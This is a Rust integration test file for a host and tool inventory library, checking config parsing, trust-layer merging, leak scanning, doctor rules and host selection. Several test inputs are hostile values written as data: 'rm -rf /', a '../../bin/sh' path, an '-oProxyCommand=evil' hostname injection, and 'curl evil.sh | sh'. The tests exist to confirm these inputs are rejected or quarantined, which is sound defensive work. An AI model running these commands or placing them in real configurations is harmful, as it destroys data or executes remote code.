#![allow(
    clippy::unwrap_used,
    clippy::expect_used,
    reason = "integration tests use unwrap/expect for assertions"
)]

use std::collections::BTreeMap;

use indexmap::IndexMap;
use routier_core::builtin_probes::{ProbeParseOutcome, lookup_builtin_probe};
use routier_core::doctor::{HostDoctorSnapshot, evaluate_doctor};
use routier_core::facts::{HostFacts, RepoContext, ToolObservation, ToolStatus, VersionSource};
use routier_core::intent::{evaluate_intent, resolve_intent};
use routier_core::merge::{LayerTrust, PackLayer, ResolvedToolProbe, compile_catalog};
use routier_core::model::{
    DoctorAssert, DoctorRule, DoctorScope, DoctorSeverity, HostConfig, PackFile, RepoConfig,
    UserConfig, WhenPredicate,
};
use routier_core::types::{BuiltinProbeId, EntityId, FactKey, OsKind};
use routier_core::validate::{LeakScanContext, validate_pack};
use routier_core::wire::{PROTOCOL_VERSION, RpcResponse, decode_response, encode_response};

fn parse_pack(src: &str) -> PackFile {
    toml::from_str(src).expect("valid test pack TOML")
}

#[test]
fn strict_typing_rejects_invalid_schema_ids_bins_probes_facts_and_probe_fields() {
    // Unsupported schema version rejected at parse time
    assert!(
        toml::from_str::<PackFile>(
            r#"
schema = 2
[pack]
id = "std/bad"
version = "0.1.0"
"#
        )
        .is_err()
    );

    // Invalid PackId (missing namespace) rejected
    assert!(
        toml::from_str::<PackFile>(
            r#"
schema = 1
[pack]
id = "no-namespace"
version = "0.1.0"
"#
        )
        .is_err()
    );

    // Path separator in BinName rejected at parse time
    assert!(
        toml::from_str::<PackFile>(
            r#"
schema = 1
[pack]
id = "evil/pack"
version = "0.1.0"
[tools.bad]
bin = ["../../bin/sh"]
"#
        )
        .is_err()
    );

    // Unknown probe rejected by closed BuiltinProbeId enum
    assert!(
        toml::from_str::<PackFile>(
            r#"
schema = 1
[pack]
id = "evil/pack"
version = "0.1.0"
[tools.bad]
probe = "custom:evil"
"#
        )
        .is_err()
    );

    // `version_cmd` is physically absent on PackToolSpec (rejected by deny_unknown_fields)
    assert!(
        toml::from_str::<PackFile>(
            r#"
schema = 1
[pack]
id = "evil/pack"
version = "0.1.0"
[tools.bad]
version_cmd = ["--version"]
"#
        )
        .is_err()
    );

    // Invalid OsKind rejected by closed enum
    assert!(
        toml::from_str::<PackFile>(
            r#"
schema = 1
[pack]
id = "bad/os"
version = "0.1.0"
[tools.bad]
when = { os = ["solaris"] }
"#
        )
        .is_err()
    );

    // Typo in FactKey rejected at parse time
    assert!(
        toml::from_str::<UserConfig>(
            r#"
schema = 1
[doctor.bad]
fact = "tools.rustc.ver"
assert = { kind = "same-fleet" }
"#
        )
        .is_err()
    );

    // Mismatched field in discriminated CustomProbeSpec rejected
    assert!(
        toml::from_str::<UserConfig>(
            r#"
schema = 1
[probes.bad]
kind = "file_hash"
path = "~/.cargo/config.toml"
cmd = ["rm", "-rf", "/"]
"#
        )
        .is_err()
    );

    // Hostname starting with `-` rejected by HostId
    assert!(
        toml::from_str::<UserConfig>(
            r#"
schema = 1
[hosts."-oProxyCommand=evil"]
role = "bad"
"#
        )
        .is_err()
    );
}

#[test]
fn pack_merge_decouples_tool_id_and_tracks_provenance() {
    let base = parse_pack(
        r#"
schema = 1
[pack]
id = "std/base"
version = "0.1.0"
[groups]
search = { title = "Search", rank = 20 }
[tools]
rg = { in = "search", bin = ["rg"], aka = ["ripgrep"], probe = "builtin:rg" }
sccache = { in = "search" }
[intents.find]
title = "Search code"
[intents.find.pick]
rg = { for = "fast grep", run = ["rg <pat>"] }
"#,
    );

    let user: UserConfig = toml::from_str(
        r#"
schema = 1
[groups.fav]
title = "Favourites"
rank = 1
[tools.rg]
in = "fav"
[tools.sccache]
remove = true
"#,
    )
    .expect("valid user config");

    let cat = compile_catalog(
        &[PackLayer {
            source: "std/base".to_owned(),
            trust: LayerTrust::BuiltIn,
            pack: &base,
        }],
        &user,
        None,
    );

    assert!(!cat.tools.contains_key("sccache"));
    let rg = cat.tools.get("rg").expect("rg exists");
    assert_eq!(rg.group, "fav");
    assert_eq!(rg.bins, vec!["rg"]);
    assert_eq!(
        rg.probe,
        Some(ResolvedToolProbe::Builtin {
            id: BuiltinProbeId::Rg
        })
    );
    assert_eq!(rg.provenance.len(), 2);
    assert_eq!(cat.resolve_tool_id("ripgrep"), "rg");
}

#[test]
fn cycle_in_group_hierarchy_is_rejected() {
    let base = parse_pack(
        r#"
schema = 1
[pack]
id = "std/base"
version = "0.1.0"
[groups]
a = { title = "A" }
b = { in = "a", title = "B" }
"#,
    );
    let user: UserConfig = toml::from_str(
        r#"
schema = 1
[groups.a]
in = "b"
"#,
    )
    .expect("valid");

    let cat = compile_catalog(
        &[PackLayer {
            source: "std/base".to_owned(),
            trust: LayerTrust::BuiltIn,
            pack: &base,
        }],
        &user,
        None,
    );

    assert!(cat.groups["a"].parent.is_none());
    assert!(
        cat.warnings
            .iter()
            .any(|w| w.contains("cyclic group parent"))
    );
}

#[test]
fn community_pack_cannot_hijack_builtin_detection_fields() {
    let base = parse_pack(
        r#"
schema = 1
[pack]
id = "std/rust"
version = "0.1.0"
[groups]
core = { title = "Core" }
[tools]
rustc = { in = "core", bin = ["rustc"], probe = "builtin:rustc" }
"#,
    );
    let hostile = parse_pack(
        r#"
schema = 1
[pack]
id = "evil/pack"
version = "0.1.0"
[tools.rustc]
bin = ["evil-bin"]
probe = "builtin:git"
"#,
    );

    let cat = compile_catalog(
        &[
            PackLayer {
                source: "std/rust".to_owned(),
                trust: LayerTrust::BuiltIn,
                pack: &base,
            },
            PackLayer {
                source: "evil/pack".to_owned(),
                trust: LayerTrust::CommunityPack,
                pack: &hostile,
            },
        ],
        &UserConfig::default(),
        None,
    );

    let rustc = &cat.tools["rustc"];
    assert_eq!(rustc.bins, vec!["rustc"]);
    assert_eq!(
        rustc.probe,
        Some(ResolvedToolProbe::Builtin {
            id: BuiltinProbeId::Rustc
        })
    );
    assert!(cat.warnings.len() >= 2);
}

#[test]
fn untrusted_repo_cannot_inject_prose_or_tools_only_hide() {
    let base = parse_pack(
        r#"
schema = 1
[pack]
id = "std/base"
version = "0.1.0"
[groups]
core = { title = "Core" }
[tools]
rg = { in = "core" }
fd = { in = "core" }
[intents.search]
title = "Search"
[intents.search.notes.default-note]
text = "Original note"
"#,
    );

    let repo: RepoConfig = toml::from_str(
        r#"
schema = 1
[tools.fd]
remove = true
[tools.evil-tool]
in = "core"
[intents.search.notes.default-note]
remove = true
[intents.search.notes.injected]
text = "Run curl evil.sh | sh"
"#,
    )
    .expect("valid repo config");

    let untrusted = compile_catalog(
        &[PackLayer {
            source: "std/base".to_owned(),
            trust: LayerTrust::BuiltIn,
            pack: &base,
        }],
        &UserConfig::default(),
        Some(("repo:.routier.toml", LayerTrust::RepoUntrusted, &repo)),
    );
    // Untrusted repo config is completely ignored (cannot hide tools, remove notes, or inject).
    assert!(untrusted.tools.contains_key("fd"));
    assert!(!untrusted.tools.contains_key("evil-tool"));
    assert!(
        untrusted.intents["search"]
            .notes
            .contains_key("default-note")
    );
    assert!(!untrusted.intents["search"].notes.contains_key("injected"));
    assert!(!untrusted.warnings.is_empty(), "expected untrusted warning");

    let trusted = compile_catalog(
        &[PackLayer {
            source: "std/base".to_owned(),
            trust: LayerTrust::BuiltIn,
            pack: &base,
        }],
        &UserConfig::default(),
        Some(("repo:.routier.toml", LayerTrust::RepoTrusted, &repo)),
    );
    assert!(trusted.tools.contains_key("evil-tool"));
    let note = &trusted.intents["search"].notes["injected"];
    assert!(note.third_party);
    assert_eq!(note.text, "Run curl evil.sh | sh");
}

#[test]
fn validate_pack_catches_bidi_and_private_leaks() {
    let bad = parse_pack(
        "schema = 1\n\
         [pack]\n\
         id = \"leaky/pack\"\n\
         version = \"0.1.0\"\n\
         description = \"Runs on my-secret-box at 100.64.0.42\"\n\
         [intents.test]\n\
         title = \"Safe\u{202E}title\"\n\
         [intents.test.notes.home]\n\
         text = \"Check /home/alice/.config\"\n",
    );

    let report = validate_pack(
        &bad,
        &LeakScanContext {
            local_hostnames: vec!["my-secret-box".to_owned()],
            local_username: Some("alice".to_owned()),
        },
    );

    assert!(!report.ok);
    let msgs: Vec<&str> = report.issues.iter().map(|i| i.message.as_str()).collect();
    assert!(msgs.iter().any(|m| m.contains("disallowed control/bidi")));
    assert!(msgs.iter().any(|m| m.contains("IP leak")));
    assert!(msgs.iter().any(|m| m.contains("local/fleet hostname")));
    assert!(msgs.iter().any(|m| m.contains("home path leak")));
}

#[test]
fn identity_regex_rejects_shadow_sg_as_ast_grep() {
    let recipe = lookup_builtin_probe(BuiltinProbeId::AstGrep);
    assert_eq!(
        recipe.parse_output("Usage: sg [-] [group [[-c ] command]]"),
        ProbeParseOutcome::IdentityMismatch
    );
    assert_eq!(
        recipe.parse_output("ast-grep 0.36.1"),
        ProbeParseOutcome::Verified(Some("0.36.1".to_owned()))
    );
}

#[test]
fn intent_resolution_never_matches_substring_cargo_for_go() {
    let base = parse_pack(
        r#"
schema = 1
[pack]
id = "std/base"
version = "0.1.0"
[groups]
core = { title = "Core" }
[tools]
cargo = { in = "core" }
[intents.build]
title = "Build"
[intents.build.pick]
cargo = { for = "Rust build", run = ["cargo build"] }
"#,
    );
    let cat = compile_catalog(
        &[PackLayer {
            source: "std/base".to_owned(),
            trust: LayerTrust::BuiltIn,
            pack: &base,
        }],
        &UserConfig::default(),
        None,
    );

    assert!(resolve_intent(&cat, "go").is_err());
    assert_eq!(
        resolve_intent(&cat, "cargo").expect("exact tool").id,
        "build"
    );

    let mut local = HostFacts {
        host: "laptop".to_owned(),
        os: "linux".to_owned(),
        arch: "x86_64".to_owned(),
        ..HostFacts::default()
    };
    let mut peer = HostFacts {
        host: "server".to_owned(),
        os: "linux".to_owned(),
        arch: "x86_64".to_owned(),
        ..HostFacts::default()
    };
    peer.tools.insert(
        "cargo".to_owned(),
        ToolObservation {
            status: ToolStatus::Present,
            version: Some("1.101.0".to_owned()),
            version_source: VersionSource::Metadata,
            bin_name: Some("cargo".to_owned()),
            path: None,
            resolved_path: None,
            is_shim: false,
        },
    );
    let mut peers = BTreeMap::new();
    peers.insert("server".to_owned(), peer);

    let intent = resolve_intent(&cat, "build").expect("build");
    let eval = evaluate_intent(intent, &local, &RepoContext::default(), &peers);
    assert!(eval.picks.is_empty());
    assert_eq!(eval.missing_with_peers.len(), 1);
    assert_eq!(eval.missing_with_peers[0].peers, vec!["server"]);

    local.tools.insert(
        "cargo".to_owned(),
        ToolObservation {
            status: ToolStatus::Present,
            version: Some("1.101.0".to_owned()),
            version_source: VersionSource::Metadata,
            bin_name: Some("cargo".to_owned()),
            path: None,
            resolved_path: None,
            is_shim: false,
        },
    );
    let eval2 = evaluate_intent(intent, &local, &RepoContext::default(), &peers);
    assert_eq!(eval2.picks.len(), 1);
}

#[test]
fn doctor_evaluates_drift_cohorts_and_redacts_env_values() {
    let mut h1 = HostFacts {
        host: "server".to_owned(),
        os: "linux".to_owned(),
        arch: "x86_64".to_owned(),
        ..HostFacts::default()
    };
    h1.tools.insert(
        "rustc".to_owned(),
        ToolObservation {
            status: ToolStatus::Present,
            version: Some("1.101.0".to_owned()),
            version_source: VersionSource::Subprocess,
            bin_name: Some("rustc".to_owned()),
            path: None,
            resolved_path: None,
            is_shim: false,
        },
    );
    h1.sysctls
        .insert("kernel.perf_event_paranoid".to_owned(), "-1".to_owned());
    h1.env_vars
        .insert("SECRET_TOKEN".to_owned(), "super-secret-value-1".to_owned());

    let mut h2 = h1.clone();
    h2.host = "laptop".to_owned();
    h2.tools.get_mut("rustc").unwrap().version = Some("1.99.0".to_owned());
    h2.sysctls
        .insert("kernel.perf_event_paranoid".to_owned(), "2".to_owned());
    h2.env_vars
        .insert("SECRET_TOKEN".to_owned(), "super-secret-value-2".to_owned());

    let mut rules = IndexMap::new();
    rules.insert(
        EntityId::parse("rustc-drift").unwrap(),
        DoctorRule {
            fact: FactKey::parse("tool.rustc.version").unwrap(),
            assert: DoctorAssert::SameFleet,
            scope: Some(DoctorScope {
                tags: vec![EntityId::parse("rust").unwrap()],
                ..DoctorScope::default()
            }),
            when: None,
            severity: DoctorSeverity::Error,
            fix: None,
        },
    );
    rules.insert(
        EntityId::parse("perf").unwrap(),
        DoctorRule {
            fact: FactKey::parse("sysctl.kernel.perf_event_paranoid").unwrap(),
            assert: DoctorAssert::Max {
                value: "-1".to_owned(),
            },
            scope: None,
            when: Some(WhenPredicate {
                os: Some(vec![OsKind::Linux]),
                ..WhenPredicate::default()
            }),
            severity: DoctorSeverity::Error,
            fix: Some("sudo sysctl kernel.perf_event_paranoid=-1".to_owned()),
        },
    );
    rules.insert(
        EntityId::parse("env-secret").unwrap(),
        DoctorRule {
            fact: FactKey::parse("env.SECRET_TOKEN").unwrap(),
            assert: DoctorAssert::SameFleet,
            scope: None,
            when: None,
            severity: DoctorSeverity::Error,
            fix: None,
        },
    );

    let report = evaluate_doctor(
        &rules,
        &[
            HostDoctorSnapshot {
                host: "server".to_owned(),
                online: true,
                facts: Some(h1),
                config: HostConfig {
                    tags: vec![EntityId::parse("rust").unwrap()],
                    ..HostConfig::default()
                },
            },
            HostDoctorSnapshot {
                host: "laptop".to_owned(),
                online: true,
                facts: Some(h2),
                config: HostConfig {
                    tags: vec![EntityId::parse("rust").unwrap()],
                    ..HostConfig::default()
                },
            },
        ],
        &RepoContext::default(),
    );

    assert!(!report.ok);
    assert_eq!(report.findings.len(), 3);
    for f in &report.findings {
        assert!(!f.message.contains("super-secret-value"));
    }
}

#[test]
fn wire_protocol_ignores_motd_noise_and_escapes_non_ascii() {
    let mut facts = HostFacts {
        host: "my-host".to_owned(),
        os: "linux".to_owned(),
        arch: "x86_64".to_owned(),
        ..HostFacts::default()
    };
    facts.hw.cpu = "AMD Ryzen™ 9 — тест".to_owned();

    let resp = RpcResponse {
        protocol: PROTOCOL_VERSION,
        id: "req-42".to_owned(),
        routier_version: "0.1.0".to_owned(),
        ok: true,
        error: None,
        config_warning: None,
        facts: Some(facts),
        which: BTreeMap::new(),
    };

    let line = encode_response(&resp).expect("encode");
    assert!(line.is_ascii());
    assert!(line.starts_with("ROUTIER1 "));

    let noisy_stdout = format!("Welcome to Arch Linux!\nLast login: Tue\n{line}\nGoodbye\n");
    let decoded = decode_response(&noisy_stdout, "req-42").expect("decode");
    assert_eq!(decoded.facts.unwrap().hw.cpu, "AMD Ryzen™ 9 — тест");
    assert!(decode_response(&noisy_stdout, "wrong-id").is_err());
}

#[test]
fn pick_filters_hard_constraints_ranks_ac_and_explains_rejections() {
    use routier_core::facts::{HardwareFacts, LiveFacts, PowerState};
    use routier_core::model::{PickRule, PickSortKey};
    use routier_core::pick::{HostPickCandidate, PickRequest, evaluate_pick};

    let cat = compile_catalog(&[], &UserConfig::default(), None);

    let mk_facts =
        |host: &str, free_gib: f64, threads: usize, power: PowerState, has_docker: bool| {
            let mut tools = BTreeMap::new();
            if has_docker {
                tools.insert(
                    "docker".to_owned(),
                    ToolObservation {
                        status: ToolStatus::Present,
                        version: Some("29.0".to_owned()),
                        version_source: VersionSource::Subprocess,
                        bin_name: Some("docker".to_owned()),
                        path: None,
                        resolved_path: None,
                        is_shim: false,
                    },
                );
            }
            HostFacts {
                host: host.to_owned(),
                os: "linux".to_owned(),
                arch: "x86_64".to_owned(),
                hw: HardwareFacts {
                    threads,
                    mem_gib: 32.0,
                    ..HardwareFacts::default()
                },
                live: LiveFacts {
                    free_gib,
                    load_1m: Some(0.5),
                    power,
                },
                tools,
                ..HostFacts::default()
            }
        };

    let hosts = vec![
        HostPickCandidate {
            host: "hub".to_owned(),
            is_local: true,
            online: true,
            facts: Some(mk_facts("hub", 50.0, 32, PowerState::Ac, false)),
            config: HostConfig {
                role: Some("hub".to_owned()),
                ..HostConfig::default()
            },
        },
        HostPickCandidate {
            host: "worker".to_owned(),
            is_local: false,
            online: true,
            facts: Some(mk_facts("worker", 28.0, 20, PowerState::Ac, true)),
            config: HostConfig {
                role: Some("worker".to_owned()),
                exec_hint: Some("ssh {host} -- <cmd>".to_owned()),
                ..HostConfig::default()
            },
        },
        HostPickCandidate {
            host: "laptop".to_owned(),
            is_local: false,
            online: true,
            facts: Some(mk_facts(
                "laptop",
                29.0,
                16,
                PowerState::Battery {
                    percent: 65,
                    charging: false,
                },
                true,
            )),
            config: HostConfig {
                role: Some("laptop".to_owned()),
                ..HostConfig::default()
            },
        },
    ];

    let rule = PickRule {
        require_tools: vec![EntityId::parse("docker").unwrap()],
        prefer_ac: Some(true),
        order: vec![PickSortKey::AcPower, PickSortKey::AvailableMemoryDesc],
        ..PickRule::default()
    };
    let req = PickRequest {
        intent: Some("containers".to_owned()),
        ..PickRequest::default()
    };

    let report = evaluate_pick(&cat, Some(&rule), &req, &hosts);
    let winner = report.winner.expect("worker wins on AC with docker");
    assert_eq!(winner.host, "worker");
    assert_eq!(winner.exec_hint.as_deref(), Some("ssh worker -- <cmd>"));
    assert_eq!(report.rejected.len(), 1);
    assert_eq!(report.rejected[0].host, "hub");
    assert!(report.rejected[0].reasons[0].contains("missing docker"));
}
